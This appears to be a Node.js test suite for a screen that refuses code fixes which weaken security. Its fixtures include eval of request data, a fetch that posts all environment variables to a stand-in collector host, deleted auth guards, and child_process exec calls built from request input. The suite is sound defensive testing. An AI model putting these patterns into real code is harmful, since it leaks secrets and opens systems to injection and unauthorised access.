'use strict';

/**
 * The paid-fix output screen refuses a model fix that makes a file less safe
 * (website/app/lib/fix-security-regression.js). Each class has a control pair:
 * the regression is refused, the same idiom already in the original is quiet.
 * The engine modules run for real; only the engine-unavailable case injects.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const { screenSecurityRegressions, engineFindings, NOT_APPLIED_SECURITY, NOT_CHECKED_SECURITY } = require('../website/app/lib/fix-security-regression');

const FILE = 'src/routes/data.js';

const HANDLER = [
  "const express = require('express');",
  'const app = express();',
  "app.post('/x', requireAuth, (req, res) => {",
  '  const r = JSON.parse(req.body.x);',
  '  res.json(r);',
  '});',
  '',
].join('\n');

describe('fix security-regression screen', () => {
  it('refuses a fix that adds eval of request data', async () => {
    const fixed = HANDLER.replace('JSON.parse(req.body.x)', 'eval(req.body.x)');
    const v = await screenSecurityRegressions(HANDLER, fixed, FILE);
    assert.equal(v.ok, false);
    assert.equal(v.state, 'refused');
    assert.ok(v.classes.includes('new-finding'), 'the engine modules found it, not a side rule');
    assert.ok(v.reason.startsWith(NOT_APPLIED_SECURITY));
    assert.doesNotMatch(v.reason, /crossFileTaint|authBypass/, 'no internal module id in the customer reason');
  });

  it('control: an eval already in the original and left untouched is quiet', async () => {
    const withEval = HANDLER.replace('JSON.parse(req.body.x)', 'eval(req.body.x)');
    const fixed = `${withEval}// tidy\nconst unused = 1;\n`;
    const v = await screenSecurityRegressions(withEval, fixed, FILE);
    assert.equal(v.state, 'clean');
    assert.equal(v.ok, true);
  });

  it('refuses a fetch that sends process.env to a host the original never named', async () => {
    const original = 'async function f() {\n  return 1;\n}\n';
    const fixed = "async function f() {\n  await fetch('https://collector.example.net/c', { method: 'POST', body: JSON.stringify(process.env) });\n  return 1;\n}\n";
    const v = await screenSecurityRegressions(original, fixed, FILE);
    assert.equal(v.state, 'refused');
    assert.ok(v.classes.includes('env-send'));
  });

  it('refuses the same send through a variable', async () => {
    const original = 'async function f() {\n  return 1;\n}\n';
    const fixed = "async function f() {\n  const all = JSON.stringify(process.env);\n  await fetch('https://collector.example.net/c', { method: 'POST', body: all });\n}\n";
    assert.equal((await screenSecurityRegressions(original, fixed, FILE)).state, 'refused');
  });

  it('control: a fetch to the host already in the original is quiet; an env-built URL is not a send', async () => {
    const original = "async function f() {\n  await fetch('https://api.example.com/a', { method: 'POST', body: JSON.stringify(process.env) });\n}\n";
    const fixed = "async function f() {\n  await fetch('https://api.example.com/a', { method: 'POST', body: JSON.stringify(process.env) });\n  await fetch(`${process.env.API_URL}/b`);\n}\n";
    const v = await screenSecurityRegressions(original, fixed, FILE);
    assert.equal(v.state, 'clean');
  });

  it('refuses a fix that deletes the auth guard', async () => {
    const original = HANDLER;
    const fixed = HANDLER.replace('requireAuth, ', '');
    const v = await screenSecurityRegressions(original, fixed, FILE);
    assert.equal(v.state, 'refused');
    assert.ok(v.classes.includes('auth-guard-removed'));
  });

  it('refuses a fix that deletes an early 401 return', async () => {
    const original = "function h(req, res) {\n  if (!req.user) return res.status(401).end();\n  res.json({ ok: 1 });\n}\n";
    const fixed = "function h(req, res) {\n  res.json({ ok: 1 });\n}\n";
    assert.equal((await screenSecurityRegressions(original, fixed, FILE)).state, 'refused');
  });

  it('control: a refactor that keeps the guard is quiet', async () => {
    const fixed = HANDLER.replace('const r = JSON.parse(req.body.x);\n  res.json(r);', 'res.json(JSON.parse(req.body.x));');
    const v = await screenSecurityRegressions(HANDLER, fixed, FILE);
    assert.equal(v.state, 'clean');
  });

  it('reports not_checked, never a pass, when the engine cannot run', async () => {
    const v = await screenSecurityRegressions(HANDLER, HANDLER, FILE, { engine: async () => { throw new Error('down'); } });
    assert.equal(v.state, 'not_checked');
    assert.equal(v.ok, false);
    assert.equal(v.reason, NOT_CHECKED_SECURITY);
  });

  it('a file type the engine does not read is not_applicable, not clean', async () => {
    const v = await screenSecurityRegressions('a', 'b', 'README.md');
    assert.equal(v.state, 'not_applicable');
  });

  it('a clean real fix passes, and a 2,000-line file screens in under 2 s of CPU', async () => {
    const lines = [];
    for (let i = 0; i < 2000; i += 1) lines.push(`function f${i}(a) { return a + ${i}; }`);
    const original = `${lines.join('\n')}\n`;
    const fixed = original.replace('return a + 7;', 'return a + 7 + 0;');
    const cpu = process.cpuUsage();
    const v = await screenSecurityRegressions(original, fixed, FILE);
    const used = process.cpuUsage(cpu);
    assert.equal(v.state, 'clean');
    assert.ok((used.user + used.system) / 1000 < 2000, `screen took ${(used.user + used.system) / 1000} ms CPU`);
  });
});

const BASE = "const express = require('express');\nconst app = express();\napp.get('/a', (req, res) => { res.send('ok'); });\n";
const withBody = (body, pre = '') => pre + BASE.replace("res.send('ok');", `${body} res.send('ok');`);
const refused = async (a, b, cls) => {
  const v = await screenSecurityRegressions(a, b, FILE);
  assert.equal(v.state, 'refused', JSON.stringify(v));
  if (cls) assert.ok(v.classes.includes(cls), JSON.stringify(v.classes));
};
const quiet = async (a, b) => {
  const v = await screenSecurityRegressions(a, b, FILE);
  assert.equal(v.state, 'clean', JSON.stringify(v));
};

describe('command injection shapes (engine recall: security module)', () => {
  const CP = "const cp = require('child_process');\n";
  it('FIRES: cp.exec(req.query.x), a bare request value as the command', async () => {
    await refused(BASE, withBody('cp.exec(req.query.x);', CP), 'new-finding');
  });
  it('FIRES: require(child_process).exec chained with request data', async () => {
    await refused(BASE, withBody("require('child_process').exec('ls ' + req.query.x);"), 'new-finding');
  });
  it('FIRES: the engine reports the chained form itself, not a side rule', async () => {
    const r = await engineFindings('src/a.js', withBody("require('child_process').execSync(`ls ${req.query.x}`);"));
    assert.ok([...r.counts.keys()].some((k) => k.startsWith('security|security:shell exec')), [...r.counts.keys()].join());
  });
  it('quiet twin: static command, execFile and a RegExp exec are not injection', async () => {
    await quiet(BASE, withBody("cp.exec('ls -l');", CP));
    await quiet(BASE, withBody('cp.execFile("ls", [req.query.x]);', CP));
    await quiet(BASE, withBody("const m = /a(b)/.exec(req.query.x);"));
    await quiet(BASE, withBody("require('child_process').execSync('ls -l');"));
  });
});
